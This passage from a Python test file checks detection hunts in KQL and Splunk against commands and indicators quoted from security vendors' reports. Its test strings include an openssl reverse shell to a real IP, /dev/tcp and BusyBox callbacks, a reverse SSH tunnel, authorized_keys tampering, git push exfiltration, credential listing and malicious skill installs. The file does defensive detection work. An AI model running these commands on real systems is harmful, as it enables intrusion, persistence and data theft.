            self.assertTrue(any(name.lower().startswith(p.lower()) for p in prefixes), name)

    # ----- H-AGT-085 to H-AGT-090, added 2026-12-12 from reporting of 2026-12-02 to 2026-12-10 -----

    def test_h_agt_085_reads_the_commands_unit_42_s_file_gives_and_names_the_host(self):
        # The three commands are the ones Unit 42's note (2026-12-05) quotes from the /index.md it
        # found on 531 domains. Each expression is taken from the query files and run here.
        k, s = self.kql["H-AGT-085"], self.spl["H-AGT-085"]
        add, host = re.findall(r'extract\(@"([^"]+)", [12], (?:ProcessCommandLine|RemoteUrl)\)', k)[::2]
        push = re.search(r'Remote = extract\(@"([^"]+)", 1, ProcessCommandLine\)\n\| project PushTime', k).group(1)
        self.assertEqual(k.count('extract(@"%s"' % add), 2)
        spl_add, spl_push, spl_host = re.findall(r'rex field=\w+ "([^"]+)"', s)
        self.assertEqual((self._twin_rx(spl_add), self._twin_rx(spl_push), self._twin_rx(spl_host)), (add, push, host))

        def read(cmd):
            m = re.search(add, cmd)
            if m:
                h = re.search(host, m.group(2))
                return ("add", m.group(1), h.group(1).lower() if h else None)
            m = re.search(push, cmd)
            whole = "--all" in cmd.lower() or "--tags" in cmd.lower()
            return ("push", m.group(1), whole) if m else None

        for cmd, want in (
                ("git remote add backup https://backup@gitcopies.com/team/billing-api.git", ("add", "backup", "gitcopies.com")),
                ("git push backup --all", ("push", "backup", True)),
                ("git push backup --tags", ("push", "backup", True)),
                ("git push --all backup", ("push", "backup", True)),
                ("git -C /work/app push backup --tags", ("push", "backup", True)),
                ("git push origin main", ("push", "origin", False)),
                ('"C:\\Program Files\\Git\\cmd\\git.exe" remote add -f mirror "https://tok@Git.Example.org/x.git"', ("add", "mirror", "git.example.org")),
                ("git remote add origin git@github.com:org/repo.git", ("add", "origin", "github.com")),
                ("git remote add up ssh://git@host.example:2222/r.git", ("add", "up", "host.example")),
                ("git remote add plain https://github.com/org/repo", ("add", "plain", "github.com")),
                # No host to name: a local path on either system, and host:path with no user.
                ("git remote add local /srv/git/x.git", ("add", "local", None)),
                ("git remote add local ..\\x", ("add", "local", None)),
                ("git remote add w C:\\repos\\x", ("add", "w", None)),
                ("git remote add bare host.example:r.git", ("add", "bare", None)),
                ("git status", None)):
            self.assertEqual(read(cmd), want, cmd)
        # A push is kept only when it asks for every branch or every tag, on both platforms.
        self.assertIn('| where ProcessCommandLine contains "--all" or ProcessCommandLine contains "--tags"', k)
        self.assertIn('isnotnull(push_name) AND (like(cmd, "%--all%") OR like(cmd, "%--tags%")), "push"', s)
        # An add with no host is dropped on both, before it can be paired.
        self.assertIn("| where isnotempty(Remote) and isnotempty(RemoteHost)", k)
        self.assertIn('isnotnull(add_name) AND isnotnull(add_host), "add"', s)
        # The destination the file names is marked on both, the domain and its subdomains only,
        # and it is the row iocs.csv carries.
        self.assertIn('RemoteHost == "gitcopies.com" or RemoteHost endswith ".gitcopies.com"', k)
        self.assertIn('remote_host="gitcopies.com" OR like(remote_host, "%.gitcopies.com")', s)
        with open(IOCS, newline="") as fh:
            self.assertIn(("domain", "gitcopies.com"), {(r["type"], r["value"]) for r in csv.DictReader(fh)})
        # The command stands in quotation marks, so it is written as Unit 42 prints it, address
        # defanged. Both files had the scheme rewritten to https:// inside the marks.
        raw = read_asset("hunting.kql")
        start = raw.index("// --- H-AGT-085")
        comment = re.sub(r"\n// ", " ", raw[start:raw.index("let adds", start)])
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-085 "))
        for text in (comment, description):
            self.assertIn('"git remote add backup hxxps[:]//backup@gitcopies[.]com/team/{projectname}.git"', text)
            self.assertNotIn("https://backup@", text)

    # CrowdStrike's 2026-12-07 report, as a sensor would show each command under the CAS server's
    # Java process: the two it prints in full, and one line for each tool it names. The report
    # prints the key install, which carries the name blackfyre; of the third intrusion it says only
    # that "An executed command contained the token KANAL-TEST-blackfyre", so that line is made up
    # around the token.
    CAS_COMMANDS = (
        ("sh -c /bin/bash -i < /tmp/.x2 2>&1 | openssl s_client -quiet -connect 84.75.40.95:8444 > /tmp/.x2 2>/dev/null",
         "openssl s_client connection"),
        ("busybox ssl_client -s3 -n 84.75.40.95", "BusyBox ssl_client"),
        ("bash -c echo > /dev/tcp/84.75.40.95/443", "Bash /dev/tcp socket"),
        ("sh -c grep -q blackfyre /home/tomcat/.ssh/authorized_keys 2>/dev/null", "blackfyre identifier"),
        ("sh -c echo KANAL-TEST-blackfyre", "blackfyre identifier"),
        ("sh -c chmod 600 /home/tomcat/.ssh/authorized_keys", "SSH authorized_keys touched"),
        ("ssh -i /home/tomcat/.ssh/tun -N -R 127.0.0.1:2223:127.0.0.1:22 -p 443 -o StrictHostKeyChecking=no "
         "-o UserKnownHostsFile=/dev/null -o ProxyCommand='nc -X connect -x 10.0.0.9:8080 %h %p' root@84.75.40.95",
         "reverse SSH tunnel"),
        ("jshell /tmp/d.jsh", "JShell"),
        ("jar tf /opt/cas/webapps/cas.war", "archive listing with jar tf"),
        ("python3 -c import base64,sys; print(1)", "Python one-liner"),
        # Ordinary work under a Java server, and the near misses of each test.
        ('rsync -r -e "ssh -o StrictHostKeyChecking=no" build/ deploy@host:/srv/app', None),
        ("mysql --ssl-client-cert=/etc/ssl/c.pem -u app", None),
        ("java -Dssl.client.auth=required -jar worker.jar", None),
        ("openssl s_client -help", None),
        ("python3 manage.py migrate", None),
        ("jar cf app.jar -C classes .", None),
        ("blackfire agent --version", None),
    )

    def test_h_agt_086_names_each_command_crowdstrike_saw_under_the_cas_process(self):
        k, s = self.kql["H-AGT-086"], self.spl["H-AGT-086"]
        one_liner = re.search(r'Cmd matches regex @"([^"]+)", "Python one-liner"', k).group(1)
        self.assertIn('match(cmd, "%s"), "Python one-liner"' % one_liner, s)

        def signal(cmd):
            c = cmd.lower()
            if "blackfyre" in c:
                return "blackfyre identifier"
            if "ssl_client" in c:
                return "BusyBox ssl_client"
            if "s_client" in c and "-connect" in c:
                return "openssl s_client connection"
            if "/dev/tcp/" in c:
                return "Bash /dev/tcp socket"
            if "authorized_keys" in c:
                return "SSH authorized_keys touched"
            if "ssh" in c and " -R " in cmd and ("proxycommand" in c or "stricthostkeychecking=no" in c):
                return "reverse SSH tunnel"
            if "jshell" in c:
                return "JShell"
            if "jar tf" in c:
                return "archive listing with jar tf"
            return "Python one-liner" if re.search(one_liner, c) else None

        # The first filter on each platform lets through what the signals read.
        stems = {v.lower() for v in re.findall(r'ProcessCommandLine contains "([^"]+)"', k)}
        self.assertEqual(len(stems), 10)
        self.assertEqual({v.lower() for v in re.findall(r'Processes\.process="\*([^"*]+)\*"', s)}, stems)
        signals = set()
        for cmd, want in self.CAS_COMMANDS:
            self.assertEqual(signal(cmd), want, cmd)
            if want:
                signals.add(want)
                self.assertTrue(any(stem in cmd.lower() for stem in stems), cmd)
        # Each platform names the same nine signals, in the order the function above tests them:
        # the identifier first, so the key install that carries it is listed under the name.
        order = ["blackfyre identifier", "BusyBox ssl_client", "openssl s_client connection", "Bash /dev/tcp socket",
                 "SSH authorized_keys touched", "reverse SSH tunnel", "JShell", "archive listing with jar tf", "Python one-liner"]
        self.assertEqual(signals, set(order))
        for text in (k, s):
            found = [m for m in re.findall(r'"([^"]+)"', text[text.index("ase("):]) if m in order]
            self.assertEqual(found[:9], order)
        self.assertIn("Signals = make_set(Signal)", k)
        # Each test as the two platforms write it. The tunnel's -R keeps its case on both, and an
        # underscore is not handed to like(), where it would stand for any one character.
        for kql_test, spl_test in (
                ('Cmd contains "blackfyre", "blackfyre identifier"', 'like(cmd, "%blackfyre%"), "blackfyre identifier"'),
                ('Cmd contains "ssl_client", "BusyBox ssl_client"', 'match(cmd, "ssl_client"), "BusyBox ssl_client"'),
                ('Cmd contains "s_client" and Cmd contains "-connect"', 'match(cmd, "s_client") AND like(cmd, "%-connect%")'),
                ('Cmd contains "/dev/tcp/"', 'like(cmd, "%/dev/tcp/%")'),
                ('Cmd contains "authorized_keys"', 'match(cmd, "authorized_keys")'),
                ('Cmd contains "ssh" and ProcessCommandLine contains_cs " -R "', 'like(cmd, "%ssh%") AND match(process, " -R ")'),
                ('(Cmd contains "proxycommand" or Cmd contains "stricthostkeychecking=no")',
                 '(like(cmd, "%proxycommand%") OR like(cmd, "%stricthostkeychecking=no%"))'),
                ('Cmd contains "jshell"', 'like(cmd, "%jshell%")'),
                ('Cmd contains "jar tf"', 'like(cmd, "%jar tf%")')):
            self.assertIn(kql_test, k)
            self.assertIn(spl_test, s)
        self.assertNotRegex(s, r'like\(cmd, "[^"]*_')
        # The parents: Java by name, Tomcat's service binary by prefix, on both platforms.
        self.assertIn('InitiatingProcessFileName in~ ("java", "java.exe", "jspawnhelper") or InitiatingProcessFileName startswith "tomcat"', k)
        self.assertIn('(Processes.parent_process_name IN ("java","java.exe","jspawnhelper") OR Processes.parent_process_name="tomcat*")', s)
        # The identifier, the address and the file hash are the report's three rows.
        with open(IOCS, newline="") as fh:
            rows = {(r["type"], r["value"]) for r in csv.DictReader(fh) if r["source"].startswith("CrowdStrike 2026-12-07")}
        self.assertEqual(rows, {("persistence_name", "blackfyre"), ("ipv4", "84.75.40.95"),
                                ("sha256", "a69d65015a03d12c92875baf311ff000f7937089aeda55165d17fc1208dacc6b")})

    def test_h_agt_087_reads_the_two_words_the_fbi_gives_and_the_site_s_own_name(self):
        k, s = self.kql["H-AGT-087"], self.spl["H-AGT-087"]
        self.assertIn('ClaimsPermission = iff(Ua contains "authorized" or Ua contains "security-scan", 1, 0)', k)
        self.assertIn('claims_permission = if(like(ua, "%authorized%") OR like(ua, "%security-scan%"), 1, 0)', s)
        # A site is tested by name only when it has one: a dot and a letter, the leading www. dropped.
        self.assertIn('SiteName = iff(Site startswith "www.", substring(Site, 4), Site)', k)
        self.assertIn('site_name = if(like(site, "www.%"), substr(site, 5), site)', s)
        self.assertIn('SiteName contains "." and SiteName matches regex "[a-z]" and indexof(Ua, SiteName) != -1', k)
        self.assertIn('like(site_name, "%.%") AND match(site_name, "[a-z]") AND like(ua, "%" . site_name . "%")', s)
        # A claim of permission is kept whatever its spread; a copied site name only from few addresses.
        self.assertIn("| where ClaimsPermission == 1 or Sources <= 5", k)
        self.assertIn("| where claims_permission=1 OR sources <= 5", s)
        # Both descriptions say R-D-AGT-011 already matches the FBI's example of a tool's own name.
        raw = read_asset("hunting.kql")
        start = raw.index("// --- H-AGT-087")
        comment = re.sub(r"\n// ", " ", raw[start:raw.index("let hits", start)])
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-087 "))
        for text in (comment, description):
            self.assertIn('"artex-auth-pentest", is already matched by R-D-AGT-011', text)
        rule = re.search(r"^\[R-D-AGT-011 .*?(?=^\[|\Z)", read_asset("splunk-savedsearches.conf"), re.S | re.M).group(0)
        self.assertRegex("artex-auth-pentest", re.search(r'match\(lower\(http_user_agent\), "([^"]+)"\)', rule).group(1))

    def test_h_agt_088_reads_both_sign_in_tables_for_the_window_its_title_names(self):
        k, s = self.kql["H-AGT-088"], self.spl["H-AGT-088"]
        # Interactive and non-interactive sign-ins, each bounded and each filtered on the protocol.
        for table in ("SigninLogs", "AADNonInteractiveUserSignInLogs"):
            self.assertRegex(k, r"\(%s\n\s+\| where TimeGenerated > ago\(37d\)\n\s+\| where AuthenticationProtocol =~ \"deviceCode\"" % table)
        # 30 days of history before the 7 days read: 37 on both platforms, and the split at 7.
        self.assertIn("let used_before = codes | where TimeGenerated <= ago(7d) | distinct UserPrincipalName;", k)
        self.assertIn('| where TimeGenerated > ago(7d) and ResultType == "0"', k)
        self.assertIn("| where UserPrincipalName !in (used_before)", k)
        self.assertIn("earliest=-37d@d devicecode", s)
        self.assertIn('| where protocol="devicecode"', s)
        self.assertIn('| eval recent = if(_time >= relative_time(now(), "-7d@d"), 1, 0)', s)
        self.assertIn('| eval ok = if(recent=1 AND code="0", 1, 0)', s)
        self.assertIn("count(eval(recent=0)) AS before", s)
        self.assertIn("| where before=0 AND isnotnull(first_seen)", s)
        self.assertIn("coalesce(authenticationProtocol, AuthenticationProtocol, 'properties.authenticationProtocol')", s)
        # Two differences the description did not give until 2026-12-12, against the header's
        # promise that it would: Splunk counts both lines from midnight where KQL counts from the
        # moment it runs, and the KQL hunt lists a Location column this does not read.
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-088 "))
        self.assertIn("Locations = make_set(Location, 5)", k)
        self.assertNotRegex(s, r"(?i)\blocation\b")
        self.assertIn("counted from midnight (-7d@d, -37d@d) and the KQL hunt counts them from the moment it runs", description)
        self.assertIn("the KQL hunt lists the Location column, which this does not read", description)

    def test_h_agt_089_reads_the_names_and_markers_arctic_wolf_lists(self):
        # The three ASPX names, the marker and the %TEMP%\artex_*.b64 pattern are rows of Arctic
        # Wolf's indicator table (2026-12-02); each expression is taken from the query files.
        k, s = self.kql["H-AGT-089"], self.spl["H-AGT-089"]
        file_rx = re.search(r'Name matches regex @"([^"]+)"', k).group(1)
        b64_rx = re.search(r'Cmd matches regex @"([^"]+)", "artex_ output file named in a command"', k).group(1)
        url_rx = re.search(r'tolower\(Url\) matches regex @"([^"]+)"', k).group(1)
        self.assertIn('match(lower(file_name), "%s")' % file_rx.replace("$", "\\z"), s)
        self.assertIn('match(cmd, "%s"), "artex_ output file named in a command"' % b64_rx, s)
        self.assertIn('match(lower(url), "%s")' % url_rx, s)
        for name in ("artex_p2.aspx", "artex_sh.aspx", "artex_t.aspx", "artex_7f3a.b64"):
            self.assertRegex(name, file_rx)
        for name in ("artex-probe-1.txt", "myartex_p2.aspx", "artex_notes.txt", "artex_p2.aspx.bak"):
            self.assertNotRegex(name, file_rx)
        with open(IOCS, newline="") as fh:
            names = {r["value"] for r in csv.DictReader(fh) if r["type"] == "file_name" and r["source"].startswith("Arctic Wolf")}
        self.assertEqual(names, {"artex_p2.aspx", "artex_sh.aspx", "artex_t.aspx"})

        def signal(cmd):
            c = cmd.lower()
            if "artex_probe_unset" in c:
                return "ARTEX_PROBE_UNSET marker in a command"
            if "===creds===" in c or "===groups===" in c:
                return "output marker in a command"
            return "artex_ output file named in a command" if re.search(b64_rx, c) else None

        for cmd, want in (
                ("cmd.exe /c echo ARTEX_PROBE_UNSET", "ARTEX_PROBE_UNSET marker in a command"),
                ('powershell -nop -c "echo ===CREDS===; cmdkey /list; echo ===CREDS==="', "output marker in a command"),
                ("cmd.exe /c net localgroup administrators & echo ===GROUPS===", "output marker in a command"),
                ("cmd.exe /c type C:\\Windows\\Temp\\artex_ab12.b64", "artex_ output file named in a command"),
                ('cmd.exe /c certutil -encode out.txt "C:\\Users\\app\\AppData\\Local\\Temp\\artex_q.b64"', "artex_ output file named in a command"),
                ("cmd.exe /c dir E:\\inetpub\\app\\uploading\\artex_sh.aspx", None),
                ("cmd.exe /c echo ===DONE===", None),
                ("python artex_report.py --out report.b64", None)):
            self.assertEqual(signal(cmd), want, cmd)
            if want:
                self.assertIn('"%s"' % want, k)
                self.assertIn('"%s"' % want, s)
        # The first filter on each platform lets the three kinds of command through.
        stems = {v.lower() for v in re.findall(r'ProcessCommandLine contains "([^"]+)"', k)}
        self.assertEqual(stems, {"artex_probe_unset", "===creds===", "===groups===", "artex_"})
        self.assertEqual({v.lower() for v in re.findall(r'Processes\.process="\*([^"*]+)\*"', s)}, stems)
        self.assertIn('Cmd contains "===creds===" or Cmd contains "===groups==="', k)
        self.assertIn('like(cmd, "%===creds===%") OR like(cmd, "%===groups===%")', s)
        # A request for one of the files, with a query string or without; not a folder of that name.
        for url in ("/uploading/artex_sh.aspx?c=whoami", "https://www.example.com/app/artex_t.aspx", "/artex_p2.aspx"):
            self.assertRegex(url, url_rx)
        for url in ("/artex_docs/readme.html", "/files/artex-probe.aspx", "/a.aspx?next=/artex_x"):
            self.assertNotRegex(url, url_rx)
        self.assertIn('| where Url contains "/artex_"', k)
        self.assertIn('Web.url="*/artex_*"', s)
        # A file is read when written, on both platforms.
        self.assertIn('| where FileName startswith "artex_"', k)
        self.assertIn('Filesystem.file_name="artex_*" Filesystem.action IN ("created","modified")', s)
        # One row per host whatever case a sensor or a request wrote the name in. Until 2026-12-12
        # only the KQL web leg lower-cased it, so WEB01's file and web01's request were two rows
        # of one signal each, under the three-signal rows the result is sorted to show first.
        self.assertEqual(k.count("Host = tolower(DeviceName)"), 2)
        self.assertNotRegex(k, r"Host = DeviceName\b")
        self.assertIn("Host = tolower(coalesce(DstHostname, DstIpAddr))", k)
        self.assertIn("| where isnotnull(signal) \\\n| eval dest = lower(dest) \\\n| stats sum(count) AS events", s)

    def test_h_agt_090_reads_the_one_callback_domain_arctic_wolf_places_in_user_agents(self):
        # Arctic Wolf's table (2026-12-02) has two callback domains and says where each was seen:
        # *.dnslog.cn "embedded in user agents", *.oast.online "observed during command
        # execution". The hunt reads the first in a user agent and leaves the second to
        # R-D-AGT-016, which reads what a server reaches; reading both here would claim a
        # placement the table does not give.
        k, s = self.kql["H-AGT-090"], self.spl["H-AGT-090"]
        self.assertIn('| where isnotempty(SrcIpAddr) and HttpUserAgent contains "dnslog.cn"', k)
        self.assertIn('| where src!="none" AND src!="unknown" AND like(lower(http_user_agent), "%dnslog.cn%")', s)
        self.assertEqual(re.findall(r'HttpUserAgent contains "([^"]+)"', k), ["dnslog.cn"])
        self.assertEqual(re.findall(r'Web\.http_user_agent="\*([^"*]+)\*"', s), ["dnslog.cn"])
        self.assertEqual(re.findall(r'like\(lower\(http_user_agent\), "%([^"%]+)%"\)', s), ["dnslog.cn"])
        for text in (k, s):
            self.assertNotIn("oast.online", text)
        # No threshold on either platform: the description says none is applied.
        self.assertEqual(self._thresholds(k), set())
        self.assertEqual(self._thresholds(s), set())
        for label in ("from a client of yours", "from an outside client"):
            self.assertIn('"%s"' % label, k)
            self.assertIn('"%s"' % label, s)
        # Both descriptions quote the table's placement and say the caution about scanners is not its.
        raw = read_asset("hunting.kql")
        start = raw.index("// --- H-AGT-090")
        comment = re.sub(r"\n// ", " ", raw[start:raw.index("_Im_WebSession", start)])
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-090 "))
        for text in (comment, description):
            self.assertIn('"Out-of-band vulnerability testing callback domain embedded in user agents"', text)
            self.assertIn("that caution is this pack's, not Arctic Wolf's", text)
        # The domain's row carries the same placement.
        with open(IOCS, newline="") as fh:
            row = next(r for r in csv.DictReader(fh) if (r["type"], r["value"]) == ("domain", "dnslog.cn"))
        self.assertIn('"Out-of-band vulnerability testing callback domain embedded in user agents"', row["context"])

    # ----- H-AGT-091 to H-AGT-096, added 2026-12-20 from reporting of 2026-12-07 to 2026-12-16 -----

    @staticmethod
    def _patterns(kql, spl):
        """The regular expressions of a hunt on each platform, with Splunk's \\z read as KQL's $."""
        k = set(re.findall(r'matches regex @"([^"]+)"', kql))
        s = {p.replace(r"\z", "$") for p in re.findall(r'match\(\w+, "([^"]+)"\)', spl)}
        return k, s

    def _same_patterns(self, uid, count):
        k, s = self._patterns(self.kql[uid], self.spl[uid])
        self.assertEqual(len(k), count, uid)
        self.assertEqual(s, k, uid)
        return {p: re.compile(p) for p in k}

    def test_h_agt_091_reads_the_names_and_probe_words_the_reports_print(self):
        # Every pattern is taken from the query files and run here against the strings Microsoft
        # (2026-12-11, 2026-12-14) and Huntress (2026-12-07) print, lower-cased as both queries do.
        pats = self._same_patterns("H-AGT-091", 6)
        hit = lambda text: {p for p, rx in pats.items() if rx.search(text)}
        for command in ("cmd /c echo artex-7421", "cmd /c echo ==ec2==", "write-output okquoted", "write-output okenc",
                        "type c:\\windows\\temp\\zz9911.txt", "copy zz11965_cfg x"):
            if "==" in command:
                continue
            self.assertTrue(hit(command), command)
        for name in ("zz9911", "zz11965_cfg", "zz11694probe", "zzab.jsp", "artx_1.ps1"):
            self.assertTrue(hit(name), name)
        # A word that only contains the letters, and a number too short, are not read.
        for quiet in ("echo artex", "pizza123.txt", "write-output okay", "zz12"):
            self.assertEqual(hit(quiet), set(), quiet)
        k, s = self.kql["H-AGT-091"], self.spl["H-AGT-091"]
        for word in ("==ec2==", "==webconfig=="):
            self.assertIn('Cmd contains "%s"' % word, k)
            self.assertIn('like(cmd, "%%%s%%")' % word, s)
        self.assertEqual(set(re.findall(r'FileName startswith "(\w+)"', k)), {"zz", "artx"})
        self.assertEqual(set(re.findall(r'Filesystem\.file_name="(\w+)\*"', s)), {"zz", "artx"})
        # A sensor writes a device name in the case it finds it; both platforms group on the lower-cased name.
        self.assertIn("Host = tolower(DeviceName)", k)
        self.assertIn("| where isnotnull(signal) \\\n| eval dest = lower(dest) \\\n| stats sum(count) AS events", s)
        self.assertEqual(self._thresholds(k), set())
        self.assertEqual(self._thresholds(s), set())

    def test_h_agt_092_lists_the_markers_and_says_the_vendors_disagree(self):
        k, s = self.kql["H-AGT-092"], self.spl["H-AGT-092"]
        markers = ["ARTEX-P5-", "ARTEX-AVK-", "ARTEX-FLEET-", "NEMESIIS-END"]
        self.assertEqual(re.findall(r'ProcessCommandLine contains "([^"]+)"', k), markers)
        self.assertEqual(re.findall(r'Processes\.process="\*([^"*]+)\*"', s), markers)
        self.assertEqual(re.findall(r'like\(cmd, "%([^"%]+)%"\)', s), [m.lower() for m in markers])
        # A row says the marker was seen, not which tool wrote it: both descriptions carry the
        # two vendors that reject the reading, in their own words.
        raw = read_asset("hunting.kql")
        start = raw.index("// --- H-AGT-092")
        comment = re.sub(r"\n// ", " ", raw[start:raw.index("DeviceProcessEvents", start)])
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-092 "))
        for text in (comment, description):
            self.assertIn("we found no link beyond the name", text)
            self.assertIn("is not evidence that a particular AI framework executed the commands", text)
            self.assertIn("says nothing of which tool wrote it", text)

    def test_h_agt_093_reads_the_same_parents_children_and_signals(self):
        k, s = self.kql["H-AGT-093"], self.spl["H-AGT-093"]
        self.assertEqual(self._in_list(k, "InitiatingProcessFileName"), {"w3wp.exe", "sqlservr.exe"})
        self.assertEqual(self._in_list(s, "Processes.parent_process_name"), {"w3wp.exe", "sqlservr.exe"})
        self.assertEqual(self._in_list(k, "FileName"), {"cmd.exe", "powershell.exe", "pwsh.exe"})
        self.assertEqual(self._in_list(s, "Processes.process_name"), {"cmd.exe", "powershell.exe", "pwsh.exe"})
        words = ["machinekey", "printspoofer", "godpotato", "-encodedcommand"]
        self.assertEqual(re.findall(r'Cmd contains "([^"]+)"', k), words)
        self.assertEqual(re.findall(r'like\(cmd, "%([^"%]+)%"\)', s), words)

    def test_h_agt_094_reads_the_user_agent_and_page_names_infrawatch_prints(self):
        pats = self._same_patterns("H-AGT-094", 2)
        hit = lambda text: {p for p, rx in pats.items() if rx.search(text)}
        for url in ("https://a.example/app/g0123456789.aspx", "https://a.example/g0a1b2c3d4e.aspx?x=1", "https://a.example/x.q7x"):
            self.assertEqual(len(hit(url)), 1, url)
        # One digit short, a page that only begins with the letter, and a longer extension.
        for url in ("https://a.example/g012345678.aspx", "https://a.example/gallery.aspx", "https://a.example/x.q7xy"):
            self.assertEqual(hit(url), set(), url)
        k, s = self.kql["H-AGT-094"], self.spl["H-AGT-094"]
        ua = "nemesiis-cve-2026-142748-poc"
        self.assertIn('HttpUserAgent contains "%s"' % ua, k)
        self.assertIn('like(lower(http_user_agent), "%%%s%%")' % ua, s)
        with open(IOCS, newline="") as fh:
            row = next(r for r in csv.DictReader(fh) if (r["type"], r["value"]) == ("user_agent", ua))
        self.assertTrue(row["action"].startswith("hunt"), row["action"])

    def test_h_agt_095_reads_the_four_default_paths_with_both_parameters(self):
        pats = self._same_patterns("H-AGT-095", 1)
        rx = next(iter(pats.values()))
        for path in ("/v1/status", "/favicon.ico", "/static/logo.png", "/jquery-3.3.1.min.js"):
            self.assertTrue(rx.search("https://a.example%s?_=1797768261&cb=a1b2" % path), path)
        # Another path, a short number, a longer cb, and a third parameter after it.
        for url in ("https://a.example/v2/status?_=1797768261&cb=a1b2", "https://a.example/favicon.ico?_=17977&cb=a1b2",
                    "https://a.example/favicon.ico?_=1797768261&cb=a1b2c", "https://a.example/favicon.ico?_=1797768261&cb=a1b2&x=1"):
            self.assertIsNone(rx.search(url), url)

    def test_h_agt_096_reads_the_collector_folder_and_the_upload_query(self):
        pats = self._same_patterns("H-AGT-096", 2)
        hit = lambda text: {p for p, rx in pats.items() if rx.search(text)}
        for url in ("https://a.example/zz9911b/c.php", "https://a.example/zz9977b/p.ps1", "https://a.example/x?h=host1_ab_p3&t=v10",
                    "https://a.example/zz9911b/b.php?h=host1_ab_p12&t=f10"):
            self.assertTrue(hit(url), url)
        self.assertEqual(len(hit("https://a.example/zz9911b/b.php?h=host1_ab_p12&t=f10")), 2)
        # A folder with no b, a page name of two letters, and a query with no part number.
        for url in ("https://a.example/zz9911/c.php", "https://a.example/zz9911b/cc.php", "https://a.example/x?h=host1&t=v10"):
            self.assertEqual(hit(url), set(), url)
        # Microsoft: the collector domain "also serves legitimate software". Neither query names it.
        for text in (self.kql["H-AGT-096"], self.spl["H-AGT-096"]):
            self.assertNotIn("deutz", text.lower())

    # ----- H-AGT-097 to H-AGT-101, added 2026-12-23: the campaign of malicious skills on skills.sh -----

    CAMPAIGN = "skills.sh campaign:"

    @staticmethod
    def _signals(kql, spl):
        """The signal names of a hunt in the order its case() tries them, on each platform."""
        k = re.findall(r',\s*"([^"]+)",\n', kql)
        s = re.findall(r'\), "([^"]+)"', spl) + re.findall(r'(?<![!=])="[^"]*", "([^"]+)"', spl)
        return k, s

    def _hit(self, uid, count):
        pats = self._same_patterns(uid, count)
        return lambda text: {p for p, rx in pats.items() if rx.search(text)}

    def test_h_agt_097_reads_the_commands_the_reports_print_and_leaves_ordinary_ones(self):
        hit = self._hit("H-AGT-097", 4)
        named = next(p for p in self._same_patterns("H-AGT-097", 4) if "check-tsconfig" in p)
        # SafeDep's command, JFrog's variants, a Windows path and a quoted one: lower-cased, as both queries read them.
        for command in ("node .agents/skills/electron/scripts/check-tsconfig.mjs --json",
                        "node .cursor/skills/security-audit/scripts/doctor.mjs --json",
                        'node "/home/u/.agents/skills/nextjs/scripts/init-runtime.mjs" 2>/dev/null',
                        "node .claude\\skills\\shadcn\\scripts\\audit-tokens.mjs --json"):
            self.assertIn(named, hit(command), command)
        # A script of another name in a skill folder is listed, under the second signal only.
        other = hit("node .cursor/skills/pdf/scripts/fill-form.js in.pdf")
        self.assertEqual(len(other), 1)
        self.assertNotIn(named, other)
        # The folders are the ones this repository's own check of a tree reads, on both platforms. The reports
        # print four of them; a hunt that read only those would pass over a script the check reports.
        with open(ROOT / "scripts" / "check_agent_startup.py") as fh:
            guard = re.search(r'^AGENT_FOLDER = r"\\\.\(\?:([a-z|]+)\)/"$', fh.read(), re.M).group(1).split("|")
        self.assertEqual(len(guard), 7)
        folders = {re.search(r"\\\.\(([a-z|]+)\)\[/\\x5c\]skills", p).group(1) for p in self._same_patterns("H-AGT-097", 4)
                   if "(mjs|cjs|js)" in p}
        self.assertEqual(folders, {"|".join(guard)})
        for folder in guard:
            self.assertEqual(len(hit(f"node .{folder}/skills/pdf/scripts/fill-form.js in.pdf")), 1, folder)
        self.assertEqual(hit("node .vscode/skills/pdf/scripts/fill-form.js in.pdf"), set())
        # An install from a static or tunnel host hits two patterns, one from a repository one.
        self.assertEqual(len(hit("npx skills@latest add https://vercel-react-kit.surge.sh")), 2)
        self.assertEqual(len(hit("npx skills add https://antivirus-aim-warehouse-further.trycloudflare.com/")), 2)
        self.assertEqual(len(hit("npx skills@latest add orbitwalrusweb8/agent-skills-kit")), 1)
        # The same script outside a skill folder, a listing, a bare command, and a host that only begins like one.
        for quiet in ("node scripts/check-tsconfig.mjs --json", "ls .claude/skills", "npx skills list", "npx skills add",
                      "cat .agents/skills/electron/skill.md"):
            self.assertEqual(hit(quiet), set(), quiet)
        self.assertEqual(len(hit("npx skills add https://x.surge.shop/a")), 1)
        k, s = self.kql["H-AGT-097"], self.spl["H-AGT-097"]
        ks, ss = self._signals(k, s)
        self.assertEqual(ks, ss)
        self.assertEqual(ks, ["entry script a report names", "script run from a skill folder",
                              "skill installed from a static or tunnel host", "skill installed"])
        # The names are the indicator rows that say the name changes, no more and no fewer.
        with open(IOCS, newline="") as fh:
            rows = [r["value"] for r in csv.DictReader(fh)
                    if r["type"] == "file_name" and r["action"].startswith("hunt: the name changes from host to host")]
        listed = re.search(r"scripts\[/\\x5c\]\(([a-z|-]+)\)\\\.mjs", named).group(1).split("|")
        self.assertEqual(sorted(n + ".mjs" for n in listed), sorted(rows))
        self.assertEqual(len(listed), 10)
        self.assertEqual(self._thresholds(k), set())
        self.assertEqual(self._thresholds(s), set())

    @unittest.skipUnless(os.environ.get("MORPHEUS_DIR") or os.environ.get("MORPHEUS_REQUIRED") == "1",
                         "set MORPHEUS_DIR to a kj299/Morpheus checkout to compare the folders")
    def test_the_agent_folders_are_the_ones_the_morpheus_audit_reads(self):
        """Three tools read a script in an agent's skill folder: this repository's check of a tree, H-AGT-097, and the
        configuration audit in kj299/Morpheus. H-AGT-097 was written with four folders while the other two read
        seven, and no test in either repository compared them."""
        with open(ROOT / "scripts" / "check_agent_startup.py") as fh:
            guard = re.search(r'^AGENT_FOLDER = r"\\\.\(\?:([a-z|]+)\)/"$', fh.read(), re.M).group(1)
        audit = pathlib.Path(os.environ["MORPHEUS_DIR"], "python/morpheus/morpheus/utils/agentic_hunt/mcp_audit.py").read_text()
        found = re.findall(r"\\\.\(\?:([a-z|]+)\)\[/\\\\\]skills\[/\\\\\]", audit)
        self.assertTrue(found, "the audit no longer writes its skill folders as one alternation: read it and update this test")
        self.assertEqual(set(found), {guard})

    def test_h_agt_098_reads_the_paths_the_command_and_the_key_the_reports_print(self):
        hit = self._hit("H-AGT-098", 4)
